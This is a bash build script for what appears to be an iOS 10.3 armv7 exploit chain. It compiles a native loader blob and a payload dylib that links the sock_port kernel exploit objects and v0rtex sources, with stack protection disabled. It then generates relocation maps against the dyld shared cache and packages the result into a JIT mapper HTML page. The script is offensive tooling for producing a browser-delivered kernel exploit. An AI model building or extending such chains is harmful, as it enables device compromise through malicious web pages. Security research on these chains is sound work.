#!/bin/bash
# Rebuild the JIT mapper page from the device-proven template.
#
# Requires: clang with the iPhoneOS 10.3 SDK, llvm-objdump, otool, python3,
#           the armv7s dyld shared cache, and the payload dylib sources.
#
# Inputs (override with env):
#   SDK      iPhoneOS10.3.sdk
#   DSC      dyld_shared_cache_armv7s
#   SRC      v0rtex payload sources (v0rtex.m, offsets.m, untar.c, libc_stubs.s)
#   PAYLOAD  payload implementation (default ../v0_payload.m; use
#            ./verify_payload.m for the probe build)
#   STAGE    intermediate dir shared with genjs.py (default /tmp/stage0)
#   ENTRY    page entry symbol (default V0MAP.entry; probe: V0MAP.probe)
set -e
cd "$(dirname "$0")"
SDK=${SDK:-/tmp/sdks/iPhoneOS10.3.sdk}
DSC=${DSC:-/tmp/lab/dsc/dyld_shared_cache_armv7s}
SRC=${SRC:-/tmp/v0rtex/src}
SP=${SP:-../sockport}
OUT=${OUT:-./out}
STAGE=${STAGE:-/tmp/stage0}
PAYLOAD=${PAYLOAD:-../v0_payload.m}
ENTRY=${ENTRY:-V0MAP.entry}
mkdir -p "$OUT" "$STAGE"

# 1. native loader blob
clang -target armv7-apple-ios10.3 -isysroot "$SDK" -marm -O2 -c loader.S -o "$OUT/loader.o"
python3 - "$OUT/loader.o" "$OUT/loader_words.json" "$OUT/loader.bin" <<'PY'
import subprocess, struct, re, sys
obj, words_out, bin_out = sys.argv[1], sys.argv[2], sys.argv[3]
text = subprocess.run(["otool", "-s", "__TEXT", "__text", obj], capture_output=True, text=True).stdout
words = []
for line in text.splitlines():
    t = line.split()
    if not t or not re.fullmatch(r"[0-9a-f]{8}", t[0]):
        continue
    for x in t[1:]:
        if re.fullmatch(r"[0-9a-f]{8}", x):
            words.append(int(x, 16))
open(words_out, "w").write(repr(words))
open(bin_out, "wb").write(struct.pack("<%dI" % len(words), *words))
print("loader", len(words) * 4, "bytes")
PY
cp "$OUT/loader.bin" "$OUT/loader_words.json" "$STAGE/"

# 2. payload dylib (sock_port exploit objects + payload)
mkdir -p "$OUT/sp"
for f in sock_port_exploit exploit_utilities iosurface kernel_memory offsets; do
  clang -target armv7-apple-ios10.3 -isysroot "$SDK" -marm -O2 -fno-objc-arc \
    -fblocks -fno-stack-protector -D_FORTIFY_SOURCE=0 -I"$SP" -c "$SP/$f.c" -o "$OUT/sp/$f.o"
done
clang -target armv7-apple-ios10.3 -isysroot "$SDK" -marm -O2 -fno-objc-arc \
  -fno-stack-protector -D_FORTIFY_SOURCE=0 -DNO_GZIP -dynamiclib -I"$SRC" \
  -o "$OUT/v0rtex.dylib" \
  "$SRC/v0rtex.m" "$SRC/offsets.m" "$PAYLOAD" ../physmap.m ../untar.c libc_stubs.s \
  "$OUT"/sp/*.o \
  -Wl,-undefined,dynamic_lookup

# 3. relocation plan + page constants
DYL="$OUT/v0rtex.dylib" CACHE="$DSC" python3 mapgen.py "$OUT/v0rtex.dylib"
python3 genjs.py
cp "$STAGE/v0map.js" "$OUT/v0map.js"
python3 mkpage.py "$OUT/loader_words.json" "$OUT/run.html" loader "$ENTRY"
echo "built $OUT/run.html, $OUT/v0rtex.dylib and $OUT/v0map.js"
